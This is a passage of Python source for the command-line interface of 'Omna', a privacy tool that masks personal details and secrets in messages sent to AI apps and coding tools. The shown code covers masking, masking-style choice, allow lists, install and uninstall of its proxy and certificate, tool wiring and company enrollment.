    s.topic(f"The latest {_count(len(rows), 'record')}" if since is None and until is None else _count(len(rows), "record"),
            "(newest last)")
    s.gap()
    today = date.today().isoformat()
    lines = []
    for r in rows:
        when = _when(r.get("ts", ""))
        lines.append((when.split(", ")[-1] if str(r.get("ts", "")).startswith(today) else when.replace(",", ""), *_log_row(r)))
    w = [max(len(x) for x in [head, *(ln[i] for ln in lines)]) + 2 for i, head in enumerate(("Time", "App", "Sent to"))]
    s.lines.append(f"  {s.D}{'Time':<{w[0]}}{'App':<{w[1]}}{'Sent to':<{w[2]}}What was hidden{s.R}")
    for when, app, to, what, mark in lines:
        s.columns(f"{when:<{w[0]}}{app:<{w[1]}}{to:<{w[2]}}", what, s.Y if mark else "")
    s.say("Records keep counts only, never what you wrote.")
    s.commands([("omna log -n 100", "More lines"), ("omna log --verify", "Check that no record was changed"),
                ("omna receipts", "The same as a page in your browser")], indent=2)
    s.show()
    return 0


def _explain_mask(r, text: str) -> None:
    """`omna mask --explain`: every catch, and why a value was left alone (#190).

    Written to the error stream, like `--counts`, so the masked text on stdout
    can still be piped or pasted. The reasons are the four a person can act on:
    a Never hide entry of theirs that matches, a category they switched off, an
    entry the engine refused, or nothing in the text at all.
    """
    from . import ruleset as ruleset_file
    from .report import kind_words

    s = Screen(sys.stderr)
    if r.catches:
        s.topic("Caught")
        s.rows([(kind_words(c["entity"]), f"hidden by {'smart' if c['layer'] == 'L3' else 'fast'} masking"
                 + (", and its check digits are right" if c["validated"] else "")) for c in r.catches])
    else:
        s.topic("Caught: nothing", "No value in this text looked like a secret or a personal detail.")

    rs = ruleset_file.summary()
    reasons: list[str] = []
    for pattern, shown in zip(rs["never_patterns"], rs["never"]):
        try:
            if re.search(pattern, text):
                reasons.append(f"{shown!r} is in your Never hide list (`omna allow`), so it is left as it is "
                               "(only an exact entry can leave a secret visible)")
        except re.error:
            reasons.append(f"your Never hide entry {pattern!r} is not a valid pattern, so it is not applied")
    for kind in rs["mask_off"]:
        reasons.append(f"{kind} is switched off (`omna categories`), so a value of that kind is not caught")
    for pattern in rs["ignored_allowlist"]:
        reasons.append(f"your Never hide entry {pattern!r} was refused by the engine: it would hide everything, "
                       f"so it does nothing")
    if rs["error"]:
        reasons.append(f"{config.ruleset_path()} {rs['error']}, so none of its entries are applied")
    if reasons:
        s.topic("Left alone", *reasons)
    s.show()


def cmd_mask(a) -> int:
    # `a.text` is a list (nargs="*") so that `omna mask app NAME` (set an app's
    # policy action to "mask") and the original `omna mask TEXT [--smart] [--counts]`
    # (mask a piece of text) can share one subcommand name — see the report for why.
    args: list[str] = a.text
    if len(args) == 2 and args[0] == "app":
        name = args[1]
        pol = Policy.load()
        pol.set_app(name, "mask")
        return _say("ok", f'"{name}" is masked', "Omna hides private details in every message from this app.", _save_policy(pol, a))

    from .engine import MaskingSession

    if not args:
        text = sys.stdin.read()
    elif len(args) == 1:
        text = sys.stdin.read() if args[0] == "-" else args[0]
    else:
        text = " ".join(args)
    from .style import REALISTIC, TOKENS

    if a.smart:
        # The smart models count as ready only in the process that loaded them
        # (the proxy does it at start). Without this, --smart silently ran the
        # rules alone every time (Muse QA 2026-11-19). Loading = hash-check the
        # files on disk, or download them on the first run.
        from . import smart as smart_models

        smart_models.download_models()
        if smart_models.mode(True) != "smart":
            _oops("The smart models could not be loaded", "This used fast masking only.")
    r = MaskingSession(smart=a.smart).mask_text(text, style=REALISTIC if a.realistic else TOKENS)
    sys.stdout.write(r.masked)
    if not r.masked.endswith("\n"):
        sys.stdout.write("\n")
    if a.counts:
        from .receipts_page import count_words

        s = Screen(sys.stderr)
        s.topic("Hidden", ", ".join(count_words(k, v) for k, v in sorted(r.counts.items())) or "nothing")
        s.show()
    if a.explain:
        _explain_mask(r, text)
    return 0


def cmd_style(a) -> int:
    """Show or change how a masked value is WRITTEN.

    Worth a command of its own because the two styles are a safety trade, not a
    preference. A numbered token that is ever left behind is visibly wrong and
    somebody notices. A realistic fake value that is left behind looks like
    ordinary data, nobody notices, and it gets committed to a repository.
    """
    from .style import REALISTIC, TOKENS, style_for_door, style_for_extension

    pol = Policy.load()
    number, fake = "[EMAIL_" + "1]", "sam.lee@" + "example.com"
    saved = None
    if a.value:
        pol.style = a.value
        saved = _save_policy(pol, a)
    s = Screen()
    real = pol.style == REALISTIC
    s.topic("What the AI sees instead of your real value")
    if saved:
        s.under(saved)
    (s.off if real else s.ok)("Numbered stand-ins" + ("" if real else "  (you use this)"),
                              f"An email becomes  {number}", "Works everywhere. If one is left behind, you notice it.",
                              *(["", "Use this:  `omna style tokens`"] if real else []))
    (s.ok if real else s.off)("Realistic made-up values" + ("  (you use this)" if real else ""),
                              f"An email becomes something like  {fake}",
                              "In your browser only. Secrets are never replaced this way.",
                              *([] if real else ["", "Use this:  `omna style realistic`"]))
    if real:
        ext = style_for_extension(pol.style, pol.doors.get("system", True))
        where = [("Browser and AI websites", "realistic"),
                 ("Coding tools", "numbered stand-ins" if style_for_door("api", REALISTIC).style == TOKENS else "realistic"),
                 ("Omna Chrome extension", "numbered stand-ins" if ext.refused else "realistic")]
        s.topic("Where each one is used")
        s.rows(where)
        s.under("", "Coding tools (Claude Code, aider, Codex, Continue, VS Code) write files. A made-up value left in a file "
                    "looks like real data, and nobody notices.",
                *(["The extension keeps numbered stand-ins, because its message is checked a second time on the way out."]
                  if ext.refused else []))
        if not pol.restore_browser:
            s.note("Restore on reply is OFF", "So you will read the made-up values too, and they look real.",
                   "To see your own values: turn on Restore on reply in the O menu, under Settings.")
    s.show()
    return 0


def _ruleset_broken(e: Exception) -> int:
    return _oops("Your lists cannot be read, so nothing changed", f"The file: {_tilde(config.ruleset_path())} ({e})",
                 "Fix or remove that file, then try again.", rc=1)


def cmd_allow(a) -> int:
    from . import ruleset as ruleset_file
    from .engine import MaskingSession

    if why := ruleset_file.company_refuses(ruleset_file.NEVER_HIDE, a.value):
        return _company_refuses(why)
    try:
        moved = MaskingSession().allow(a.value)
    except ValueError as e:
        return _ruleset_broken(e)
    return _say("ok", moved or f'"{a.value}" is on your Never hide list', "Omna leaves it visible, starting with your next message.", "",
                "Your list is in the O menu, under Settings." if sys.platform == "darwin" else "See your list:  `omna status --details`",
                "Is it a key or a password? Then the AI will see it too. All other secrets stay hidden.")


def cmd_mask_always(a) -> int:
    from . import ruleset as ruleset_file
    from .engine import MaskingSession

    if not re.fullmatch(r"[A-Z][A-Z_]*", a.label):
        return _oops("The label can only have capital letters and _", f"Like CLIENT or PROJECT_NAME. You typed {a.label!r}.")
    value = a.value.strip()
    if len(value) < 2:
        return _oops("The word needs at least 2 characters", "For example:  `omna mask-always \"Acme Corp\"`")
    if why := ruleset_file.company_refuses(ruleset_file.ALWAYS_MASK, value):
        return _company_refuses(why)
    try:
        moved = MaskingSession().mask_always(value, a.label)
    except ValueError as e:
        return _ruleset_broken(e)
    return _say("ok", moved or f'"{value}" is on your Always mask list',
                f"Omna hides it every time, in every app, starting with your next message. The AI sees [{a.label}_" + "1] instead.", "",
                "Your list is in the O menu, under Settings." if sys.platform == "darwin" else "See your list:  `omna status --details`")


def cmd_forget(a) -> int:
    from . import vault
    from .engine import MaskingSession

    MaskingSession().forget()
    return _say("ok", "Omna forgot every value it had hidden",
                "The list on this computer is empty again" + (", and its key is gone from your Keychain." if vault._kc_supported() else "."),
                "A running Omna forgets too, with your next message. New stand-ins start again at 1.",
                "Your records are not touched.")


# The ChatGPT app reads Codex's settings only when it starts.
REOPEN_CHATGPT = "Quit the ChatGPT app and reopen it."


def _codex_in_chatgpt_app() -> bool:
    """Omna's line is in Codex's settings and the ChatGPT app (which is Codex) is on this Mac."""
    try:
        return codex.APP.exists() and codex.status(codex.settings_file())["ours"]
    except (OSError, ValueError):  # a settings file Omna cannot read never stops a screen
        return False


def _auto_wire_other_tools(port: int) -> None:
    """Wire aider and Codex CLI too, but only if they're actually installed —
    `omna init` shouldn't scatter config files for tools the person doesn't use.
    Never let one tool's failure (e.g. a read-only config file) stop `omna init`
    before it reaches the Mac system-proxy + certificate setup that follows."""
    if shutil.which("aider"):
        try:
            ch = aider.init(port)
            files = ([str(aider.conf_file())] if ch["openai_base"] else []) + ([str(aider.env_file())] if ch["anthropic_base"] else [])
            if files:
                _one_line("ok", "aider is connected", f"Its settings: {', '.join(files)}")
            if why := ch["problem"] or aider.problem(port):
                _one_line("note", f"WARNING: aider is NOT protected. {why}")
        except OSError as e:
            _one_line("note", f"WARNING: aider could not be connected ({e}). Everything else continues.")
    if shutil.which("codex") or codex.detected():
        try:
            ch = codex.init(codex.settings_file(), port)
            if ch["base_url"]:
                _one_line("ok", "Codex is connected", f"Its settings: {codex.settings_file()}"
                          + (f"  {REOPEN_CHATGPT}" if codex.APP.exists() else ""))
            elif ch.get("problem"):
                _one_line("note", f"WARNING: Codex was NOT connected. {ch['problem']}")
            xst = codex.status(codex.settings_file())
            if xst["base_url"] == f"{config.base_url(port)}/v1" and not xst["routed"]:
                _one_line("note", f"WARNING: Codex is NOT protected. {xst['problem']}")
        except (OSError, ValueError) as e:  # ValueError: the file is not UTF-8 text
            _one_line("note", f"WARNING: Codex could not be connected ({e}). Everything else continues.")
    if continue_dev.detected():
        try:
            ch = continue_dev.init(port)
            if ch["models_wired"]:
                _one_line("ok", "Continue is connected", f"{', '.join(ch['models_wired'])} in {continue_dev.config_file()}")
        except OSError as e:
            _one_line("note", f"WARNING: Continue could not be connected ({e}). Everything else continues.")


def _open_claude_code() -> int:
    """How many Claude Code windows are open on this computer."""
    try:
        out = subprocess.run(["pgrep", "-x", "claude"], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.SubprocessError):
        return 0
    return len(out.split())


def cmd_init(a) -> int:
    rc = _init(a)
    # Bug 3 (1.20): the install line is also how people update, and it runs
    # `omna init` first. Whether or not the steps above finished, a copy of an
    # older version must not be left running.
    if _replace_older_service(a) and (_health(a.port) or {}).get("plugin") == config.plugin_version():
        _one_line("ok", f"Omna is updated. Version {config.plugin_version()} is running now.")
    return rc


def _init(a) -> int:
    # A (re)install starts a new session: the list of hidden values is emptied
    # (owner decisions 5-7). The Keychain keys stay (decision 17).
    config.end_session()
    # Item 14 (owner 2026-12-12): a short screen by default; `--details` prints
    # every step as before, the administrator commands included. Warnings and
    # failures always show.
    details = getattr(a, "details", False)
    path = claude_code.settings_file("project" if a.project else "user")
    on_mac = sys.platform == "darwin" and not a.no_system
    ch = claude_code.init(path, a.port, system=on_mac)
    if details:
        _one_line("ok", "Claude Code is connected", f"Its settings: {path}",
                  *([f"A copy of your old settings: {ch['backup']}"] if ch["backup"] else []),
                  "It goes through the Mac-wide setting, so its Remote Control keeps working." if claude_code.status(path)["via_system"]
                  else f"{claude_code.ENV_KEY}={config.base_url(a.port)}",
                  "It runs `omna ensure` before each chat.",
                  "Other tools: set ANTHROPIC_BASE_URL or OPENAI_BASE_URL to the same address.")
    with _quiet_unless(details):
        _auto_wire_other_tools(a.port)
        _pair_chrome()
    restart = False
    s = Screen(wrap=sys.stdout.isatty())
    if on_mac:
        from .mac import setup as mac_setup

        _system_door_on()
        if not details:
            _one_line("topic", "Omna needs your Mac password once, so it can check the messages going to AI.",
                      "See exactly what it runs:  `omna init --details`")
        with _quiet_unless(details):
            res = mac_setup.apply(api_port=a.port)
        if res.get("sudo_rc", 0) != 0:
            # #50: no terminal for the password, wrong password, or cancelled.
            # Nothing was installed, so nothing on this Mac is masked yet —
            # Claude Code included, since it goes through the same Mac-wide door.
            route = _mac_apps_route()
            if route and route[1]:
                # Row 37: set up before (an AI agent re-ran the install line): still on.
                # Bug 3 (1.20): that is an update, not a failure. It ended with exit
                # code 1 and told the person to open Terminal, with nothing left to do.
                _one_line("note", "The Mac password step did not run (it needs the Terminal app). Omna stays as it was set up before.")
                return 0
            _one_line("bad", "NOT finished: the Mac password step did not complete, so nothing is masked yet.",
                      "Open the Terminal app, type `omna init`, and type your Mac password when asked.")
            return 1
        s.ok("Omna is active. Everything you send to AI from this Mac is masked.",
             "That covers AI apps, AI websites in your browsers, and coding tools.",
             "The O icon in the menu bar shows what Omna hides.")
        from .mac import browsers

        browsers.bring_back()       # item 77; a service that starts after this does it once more
        # An app or browser open since before this setup keeps its old connection (and
        # an open Claude Code window trusts only the old certificate) until it restarts.
        restart = True
        vs = res.get("vscode")
        if vs is not None:
            skip = vs.get("skipped")
            if skip:
                s.note(f"WARNING: VS Code was NOT fully connected ({skip}). Its AI chat may not be masked.")
            elif vs.get("proxy") and details:
                s.ok("VS Code is connected", "Copilot Chat, Cline and similar extensions are masked.")
    else:
        # No system-wide setup (Linux, or --no-system): only the wired coding tools are covered (B26).
        s.ok("Omna is active for Claude Code and the other coding tools it found.",
             *(["The Mac-wide part was skipped, because you asked for that (--no-system)."] if a.no_system else []))
    if restart:
        s.topic("To use Omna, restart your AI apps and browsers.")
    elif _codex_in_chatgpt_app():
        s.topic(f"To use Omna, {REOPEN_CHATGPT[0].lower()}{REOPEN_CHATGPT[1:]}")
    s.gap()
    s.commands([("omna status", "Is Omna on, and what is protected?"), ("omna uninstall", "Remove Omna. Dragging it to the Trash is not enough.")],
               indent=2)
    from . import installping

    if installping.send_install():
        s.say("Omna counted one install at omna.dev: a random id and the version, nothing else. To turn that off: OMNA_NO_TELEMETRY=1")
    s.show()
    return 0


@contextlib.contextmanager
def _quiet_unless(details: bool):
    """Item 14: hold a step's lines back on the short screen; its warnings
    and failures are still printed."""
    if details:
        yield
        return
    buf = io.StringIO()
    try:
        with contextlib.redirect_stdout(buf):
            yield
    finally:
        for line in buf.getvalue().splitlines():
            if "WARNING" in line or "NOT " in line:
                print(line)


def cmd_menubar(a) -> int:
    from . import menubar

    return menubar.run(a.port)


# What Omna made OUTSIDE its own folder in earlier versions (owner item 48,
# 2026-12-09), each with the plain words `omna uninstall` prints.
def _leftovers() -> list[tuple[Path, str]]:
    from . import smart as smart_models
    home = Path.home()
    return ([(p, "an old copy of the smart masking models") for p in smart_models.old_model_caches()]
            + [(home / "Library" / "Application Support" / "Omna", "the retired Mac app's search model"),
               (home / "Library" / "Caches" / "dev.omna.plugin.app", "the menu bar's web cache"),
               (home / "Library" / "WebKit" / "dev.omna.plugin.app", "the menu bar's web storage")])


def _remove_leftovers() -> list[tuple[bool, str]]:
    """Delete Omna's leftovers outside ~/.omna. Returns (deleted?, one plain
    sentence) per folder that was there."""
    lines = []
    for path, what in _leftovers():
        if not path.exists():
            continue
        try:
            shutil.rmtree(path)
            lines.append((True, f"{what}: {_tilde(path)}"))
        except OSError as e:
            lines.append((False, f"Could not delete {_tilde(path)} ({what}): {e}. Remove it by hand."))
    return lines


def _tilde(path: Path) -> str:
    s, home = str(path), str(Path.home())
    return "~" + s[len(home):] if s.startswith(home + os.sep) else s


def _remove_local_state() -> str | None:
    """Stop the proxy and delete everything Omna keeps on this computer
    (registry, receipts, settings, keys). Used where there is no Mac set-up
    to revert: uninstall used to leave all of it — the proxy still running,
    and registry.json with its real values still on disk — on Linux and
    Windows. Returns an error text when the folder could not be deleted."""
    from . import vault

    try:
        pid = int(config.pid_path().read_text().strip() or 0)
    except (OSError, ValueError):
        pid = 0
    if pid:
        try:
            os.kill(pid, signal.SIGTERM)
        except (ProcessLookupError, PermissionError):
            pass
        deadline = time.monotonic() + 2.0
        while time.monotonic() < deadline:
            try:
                os.kill(pid, 0)
            except (ProcessLookupError, PermissionError):
                break
            time.sleep(0.05)
    error = None
    home = config.home()
    try:
        receipts.keep_anchor()      # decision 17: the chain continues after a reinstall
    except Exception:  # noqa: BLE001 — never stop an uninstall
        pass
    if home.exists():
        try:
            shutil.rmtree(home)
        except OSError as e:
            error = str(e)
    vault.delete_key(vault.ACCOUNT)
    # The records key stays (decision 17).
    return error


def cmd_uninstall(a) -> int:
    mac = sys.platform == "darwin"
    place = config.this_computer()
    s = Screen()
    s.topic(f"Removing Omna from {place}.", *(["Your Mac will ask for your password once, to put the Mac's settings back.",
                                             "See exactly what it runs:  `omna uninstall --details`"] if mac else []))

    def show(text: str) -> None:
        """Whoever read this screen may be gone (`| head`): go on without one, the job must still finish."""
        try:
            print(text, flush=True)
        except BrokenPipeError:
            sys.stdout = open(os.devnull, "w", encoding="utf-8")  # noqa: SIM115 — for the rest of this command

    show(s.text())
    s = Screen()

    def done(what: str, more: str = "") -> None:
        """Shown the moment it has happened: an uninstall cut short must not hide what it already undid."""
        show("\n".join(Screen().rows([(what, more)], width=31, indent=2, mark="ok").lines))

    stays: list[str] = []                       # old files that could not go: said, but nothing waits for them
    wrong: list[tuple[str, list[str]]] = []     # (what, what to do)
    restart = _open_claude_code()
    # Both places `omna init` can have wired (it is run once per user, and
    # again with --project in a repo): un-wiring only the one named on this
    # command line left the other pointing at a proxy that is about to go.
    paths = [claude_code.settings_file("user")]
    project = claude_code.settings_file("project")
    if project not in paths and (a.project or project.exists() or project.with_name(project.name + ".omna-backup").exists()):
        paths.append(project)
    touched = [_tilde(p) for p in paths if any(claude_code.uninstall(p).values())]
    if touched:
        done("Claude Code settings put back", ", ".join(touched))
    ach = aider.uninstall()
    if ach["openai_base"] or ach["anthropic_base"]:
        done("aider settings put back", "")
    try:
        codex_back = codex.uninstall(codex.settings_file())["base_url"]
    except (OSError, ValueError):  # a settings file Omna cannot read never stops the uninstall
        codex_back = False
    if codex_back:
        done("Codex settings put back", "")
    if extension_auth.unregister():
        done("Link to Chrome removed", "")
    if continue_dev.uninstall()["models_unwired"]:
        done("Continue settings put back", "")
    # Decision 17 (owner 2026-12-07): on one computer the record file is
    # deleted with Omna — no copy in the home folder any more. The Keychain
    # keeps the key and the last record's fingerprint, so a reinstall
    # continues the same chain.
    # Before ~/.omna (which holds the install id) is deleted below.
    from . import company, installping

    if company.joined():
        company.leave()
    installping.send_uninstall()
    home = config.home()
    had_models = (home / "models").exists()
    home_error = None
    if mac:
        from .mac import setup as mac_setup

        with _quiet_unless(a.details):
            res = mac_setup.revert()
        done("Menu bar icon removed", "")
        # Say "removed" only for what was read back as gone (#49): the admin
        # step can fail partway, and it used to be reported as done anyway.
        proxy_left, cert_left = res.get("proxy_left", []), res.get("cert_left", False)
        from .mac import certs, netproxy

        if not proxy_left:
            done("Mac settings put back", "nothing goes through Omna any more")
        if not cert_left:
            done("Omna's certificate removed", "")
        for svc in proxy_left:
            wrong.append((f"The network \"{svc}\" still has Omna's setting on",
                          ["Take it off by hand:", *(f"    `sudo {line}`" for line in netproxy.pac_off_commands([svc]))]))
        if cert_left:
            wrong.append((f"\"{certs.CA_NAME}\" is still in the System keychain",
                          ["Take it out by hand:", f"    `sudo {certs.delete_command()}`"]))
        if not res.get("home_removed", True):
            home_error = res["home_error"]
    else:
        home_error = _remove_local_state()
    if home_error:
        wrong.append((f"Could not delete {_tilde(home)} ({home_error})", ["It may still hold real values. Delete that folder by hand."]))
    # Owner item 48 (2026-12-09): say plainly what was deleted and what was kept.
    if not home.exists():
        done("Omna's data deleted", "records, lists, hidden values" + (", the smart masking models" if had_models else "")
                     + f" ({_tilde(home)})")
    for ok, line in _remove_leftovers():
        done("Old files deleted", line) if ok else stays.append(line)
    # Last: the program itself (owner 2026-12-25: one command, and the last
    # line names no second one). Kept when a step failed: with the program
    # gone, nothing could finish the job.
    state, detail = _remove_program() if not wrong else ("", "")
    if state == "removed":
        done("The program removed", "")
    for line in stays:
        s.note(line)
    for what, fix in wrong:
        s.bad(f"WARNING: {what}", *fix)
    if wrong:
        s.say("Omna is NOT fully removed yet. Fix the lines above, then run `omna uninstall` again.")
        show(s.text())
        return 1
    if mac:
        s.topic("What stays", "One key and the last record's fingerprint, in your Keychain. If you install Omna again, your records continue from there.",
                "Reports you saved yourself.")
    # An open ChatGPT app still holds Omna's address, where nothing answers any more.
    once = ((["Restart your open Claude Code windows.", "(`claude --resume` keeps the chat)"] if restart else [])
            + ([REOPEN_CHATGPT] if codex_back and codex.APP.exists() else []))
    if once:
        s.topic("Two things to do once" if restart and len(once) == 3 else "One thing to do once", *once)
    if state == "removed":
        s.say("To come back any time:", f"`{COME_BACK}`")
        s.topic(f"Omna is removed from {place}.")
    elif state == "kept":
        s.topic(f"Omna no longer masks anything on {place}.",
                f"This copy was not put here by the install line, so its files stay where they are: {detail}")
    else:
        s.bad(f"WARNING: Omna no longer masks anything on {place}, but its program could not be removed", f"{detail}.")
    show(s.text())
    return 1 if state == "failed" else 0


def _remove_program() -> tuple[str, str]:
    """Delete the program this command is. ("removed", "") when it is gone;
    ("kept", where) for a copy the install line did not make (a developer's
    checkout, another tool that uses omna-plugin); ("failed", why)."""
    prefix = Path(sys.prefix).resolve()       # resolved: the links below are compared resolved too
    if getattr(sys, "frozen", False):
        # The Homebrew build: Homebrew put it there, so Homebrew removes it.
        brew = shutil.which("brew")
        if not brew:
            return "failed", "Homebrew was not found; remove Omna with Homebrew"
        done = subprocess.run([brew, "uninstall", "omna"], capture_output=True, text=True, check=False)
        return ("removed", "") if done.returncode == 0 else (
            "failed", "Homebrew said: " + ((done.stderr or done.stdout).strip().splitlines() or ["no reason given"])[-1])
    try:
        import tomllib
        tool = tomllib.loads((prefix / "uv-receipt.toml").read_text(encoding="utf-8")).get("tool", {})
    except (OSError, ValueError):
        return "kept", str(prefix)
    if [r.get("name") for r in tool.get("requirements", [])] != ["omna-plugin"]:
        return "kept", str(prefix)
    try:
        # What `uv tool uninstall omna-plugin` does: the `omna` command's link, then its folder.
        # shortcut: where uv copies the command instead of linking it (Windows), the copy stays; unlink it when Omna ships there.
        for entry in tool.get("entrypoints", []):
            link = Path(entry.get("install-path", ""))
            if link.is_symlink() and prefix in link.resolve().parents:
                link.unlink()
        shutil.rmtree(prefix)
    except OSError as e:
        return "failed", f"{e}; delete {prefix} by hand"
    return "removed", ""


def cmd_tools(a) -> int:
    pol = Policy.load()
    s = Screen()
    s.topic("Your coding tools")
    for name in sorted({*KNOWN_TOOLS, *pol.tools}):
        state = pol.tools.get(name)
        if name == NOTED_ONLY:
            s.rows([(name, "not covered yet")], width=14, mark="off")
            continue
        s.rows([(name, {"on": "ON", "off": "OFF"}.get(str(state), str(state or "not set")))], width=14,
               mark="ok" if state == "on" else "off")
    s.say("Turn one on:   `omna enable codex`", "Turn one off:  `omna disable codex`")
    s.show()
    return 0


# The tools `omna enable` / `omna disable` know. "cursor" only records the choice
# (README); any other word is a typo, never silently "on" (reviewer F11, 2026-12-12).
KNOWN_TOOLS = ("claude-code", "aider", "codex", "continue", "cursor")
NOTED_ONLY = "cursor"


def _set_tool(a, state: str) -> int:
    pol = Policy.load()
    if a.tool not in KNOWN_TOOLS and a.tool not in pol.tools:
        import difflib
        near = difflib.get_close_matches(a.tool, KNOWN_TOOLS, n=1, cutoff=0.5)
        return _oops(f"{a.tool!r} is not a tool Omna knows", *([f"Did you mean {near[0]!r}?"] if near else []),
                     f"Tools: {', '.join(KNOWN_TOOLS)}")
    pol.tools[a.tool] = state
    problem = None
    if a.tool == "claude-code":
        path = claude_code.settings_file("user")
        if state == "on":
            claude_code.init(path, a.port, system=sys.platform == "darwin" and bool(pol.doors.get("system")))
        else:
            claude_code.uninstall(path)
    elif a.tool in ("aider", "codex"):
        if state == "off":
            aider.uninstall() if a.tool == "aider" else codex.uninstall(codex.settings_file())
        elif not (shutil.which(a.tool) or a.tool == "codex" and codex.detected()):
            _say("bad", f"{a.tool} was not found on {config.this_computer()}", "Install it first, then:", f"    `omna enable {a.tool}`")
            return 1
        elif a.tool == "aider":
            problem = aider.init(a.port)["problem"] or aider.problem(a.port)
        else:
            path = codex.settings_file()
            ch = codex.init(path, a.port)
            xst = codex.status(path)
            if ch.get("problem") or not xst["routed"]:
                problem = ch.get("problem") or xst["problem"]
    elif a.tool == "continue":
        if state == "off":
            continue_dev.uninstall()
        elif continue_dev.detected():
            ch = continue_dev.init(a.port)
            if not continue_dev.status()["wired"]:
                problem = ch.get("skipped") or (f"No model in {_tilde(Path(continue_dev.config_file()))} goes through Omna. "
                                                "Omna covers anthropic and openai models without an address (apiBase) of their own.")
        else:
            _say("bad", "Continue was not set up on this computer yet",
                 f"Its settings file is missing: {_tilde(Path(continue_dev.config_file()))}",
                 "Open Continue once (it makes that file itself), then:", "    `omna enable continue`")
            return 1
    when = _save_policy(pol, a)
    reopen = [REOPEN_CHATGPT] if a.tool == "codex" and codex.APP.exists() else []
    if a.tool == NOTED_ONLY:
        _say("note", f"Saved: {a.tool} is {state.upper()}, but Omna does not cover it yet",
             "What you type there goes to the AI as it is, on or off.", when)
    elif problem:
        _say("bad", f"{'Codex' if a.tool == 'codex' else a.tool} is NOT protected", str(problem), when)
    elif state == "on":
        _say("ok", f"{a.tool} is ON", "Omna hides private details in what it sends.", *reopen, when)
    else:
        _say("off", f"{a.tool} is OFF", "Omna took its own settings out of it.", *reopen, when, "", f"Turn it back on:  `omna enable {a.tool}`")
    return 0


def cmd_enable(a) -> int:
    return _set_tool(a, "on")


def cmd_disable(a) -> int:
    return _set_tool(a, "off")


def _quoted(name: str) -> str:
    """An app's name inside a command to paste: a name can never run anything."""
    return shlex.quote(clean(name))


def cmd_apps(a) -> int:
    pol = Policy.load()
    s = Screen()
    skips = sorted(n for n, action in pol.apps.items() if action == "bypass")
    if skips:
        s.ok("Omna checks every app, except these")
        s.rows([(n, f"skips Omna.  Check it again:  `omna mask app {_quoted(n)}`") for n in skips])
    else:
        s.ok("Omna checks every app", "You have not let any app skip Omna.")
    if pol.deep_apps:
        s.topic("Also checked, although they ignore the Mac's settings", *pol.deep_apps)
    s.say("Let an app skip Omna:  `omna bypass app \"NAME\"`")
    s.show()
    return 0


def cmd_bypass(a) -> int:
    pol = Policy.load()
    pol.set_app(a.name, "bypass")
    return _say("note", f'"{a.name}" skips Omna now', "Its messages go to the AI as they are, and Omna writes no record of them.",
                _save_policy(pol, a), "", f"Check it again:  `omna mask app {_quoted(a.name)}`")


def cmd_capture(a) -> int:
    pol = Policy.load()
    if a.off:
        if a.name not in pol.deep_apps:
            return _oops(f'Omna does not add "{a.name}"', "It adds: " + (", ".join(pol.deep_apps) or "no app"), rc=1)
        pol.deep_apps = [n for n in pol.deep_apps if n != a.name]
        pol.doors["deep"] = bool(pol.deep_apps)
        return _say("off", f'Omna no longer adds "{a.name}" by itself', "If it follows the Mac's settings, it is still checked.",
                    _save_policy(pol, a))
    if a.name not in pol.deep_apps:
        pol.deep_apps.append(a.name)
    pol.doors["deep"] = True
    return _say("note", f'Omna will also try to check "{a.name}"', "macOS may ask you to allow it first.",
                "See if it worked:  `omna status`", _save_policy(pol, a))


def cmd_hosts(a) -> int:
    pol = Policy.load()
    s = Screen()
    if a.action is None:
        if not s.fancy:                 # one address per line, for scripts
            print("\n".join(pol.hosts))
            return 0
        s.topic(f"The {len(pol.hosts)} AI addresses Omna checks", "Omna opens only these. Every other website is left alone.", "")
        s.grid(list(pol.hosts), columns=2, indent=6)
        s.say("Add one:       `omna hosts add HOST`", "Take one out:  `omna hosts remove HOST`")
        s.show()
        return 0
    if not a.host:
        return _oops("Which address?", f"For example:  `omna hosts {a.action} ai.example.com`", rc=1)
    if a.action == "add":
        pol.add_host(a.host)
        return _say("ok", f"Omna now checks {a.host}", _save_policy(pol, a))
    pol.remove_host(a.host)
    return _say("off", f"Omna no longer checks {a.host}", "Messages to it go out as they are.", _save_policy(pol, a))


def _company_screen(d: dict, title: str) -> Screen:
    s = Screen()
    s.ok(title)
    return _company_facts(s, d)


def _company_facts(s: Screen, d: dict) -> Screen:
    from . import company

    s.rows([("Company", d["company_name"]), ("Team", d.get("team") or "(none)")])
    s.topic("What your company sees")
    s.under("This computer's name, its system, its Omna version, your team, which version of the rules it uses "
            "and when it was last seen.",
            "Once an hour: how many of each kind Omna hid (like 12 emails), how many messages it blocked, "
            "and how often it was paused or stopped.",
            *(["Also once an hour: which AI apps were used, by name (like ChatGPT in Chrome), and how many messages each "
               "one got; how many uploads Omna checked; how many things went out as they were and why (like a PDF Omna "
               "could not read); and how long Omna was off."] if company.more_facts() else []),
            "Omna's company service also gets a random ID and a public key for this computer, to know the counts are its own.",
            "Never your messages, what Omna hid, your files or their names, or a web address." if company.more_facts() else
            "Never your messages, what Omna hid, your files or the websites you use.")
    s.topic("What your company decides here")
    s.under(*(company.decides() or ["Nothing yet. Your own settings apply."]))
    s.under("", "Leave the company:  `omna enroll --forget`")
    return s


def _company_refuses(why: str) -> int:
    return _oops("Nothing changed", why, "See what it decides:  `omna enroll`", rc=1)


def cmd_enroll(a) -> int:
    from . import company

    if a.key:
        try:
            d = company.join(a.key, a.team, a.service, a.service_key)
        except company.CompanyError as e:
            return _oops("This computer did not join the company", str(e), "Omna still hides your private data.", rc=1)
        _company_screen(d, f"This computer joined {d['company_name']}").show()
        return 0
    pol = Policy.load()
    if a.forget:
        left = company.load() if company.joined() else None
        told = company.leave() if left else True
        pol = Policy.load()         # leaving put the person's own settings back
        pol.unenroll()
        pol.save()
        if left:
            return _say("ok", f"This computer left {left['company_name']}", "Omna still hides your private data.",
                        *([] if told else ["Your company could not be told: there was no answer. Tell your Omna admin."]))
        return _say("ok", "This computer has no company name on it any more", "Its reports are not grouped under a company or department.")
    if a.org or a.dept:
        pol.enroll(org=a.org or "", dept=a.dept or "")
        pol.save()
    elif company.joined():
        _company_screen(company.load(), "This computer is in a company").show()
        return 0
    elif gone := company.load().get("removed_from"):
        return _say("off", f"{gone} removed this computer", "Its rules no longer apply here, and nothing is sent to it.",
                    "Omna still hides your private data.")
    s = Screen()
    if not (pol.org or pol.dept):
        s.off("This computer is not enrolled in a company", "A company can group its reports by department:",
              "    `omna enroll --org \"Acme Inc\" --dept engineering`").show()
        return 0
    s.ok("This computer is enrolled")
    s.rows([("Company", pol.org or "(none)"), ("Department", pol.dept or "(none)"), ("Device", pol.device_id or "(none)")])
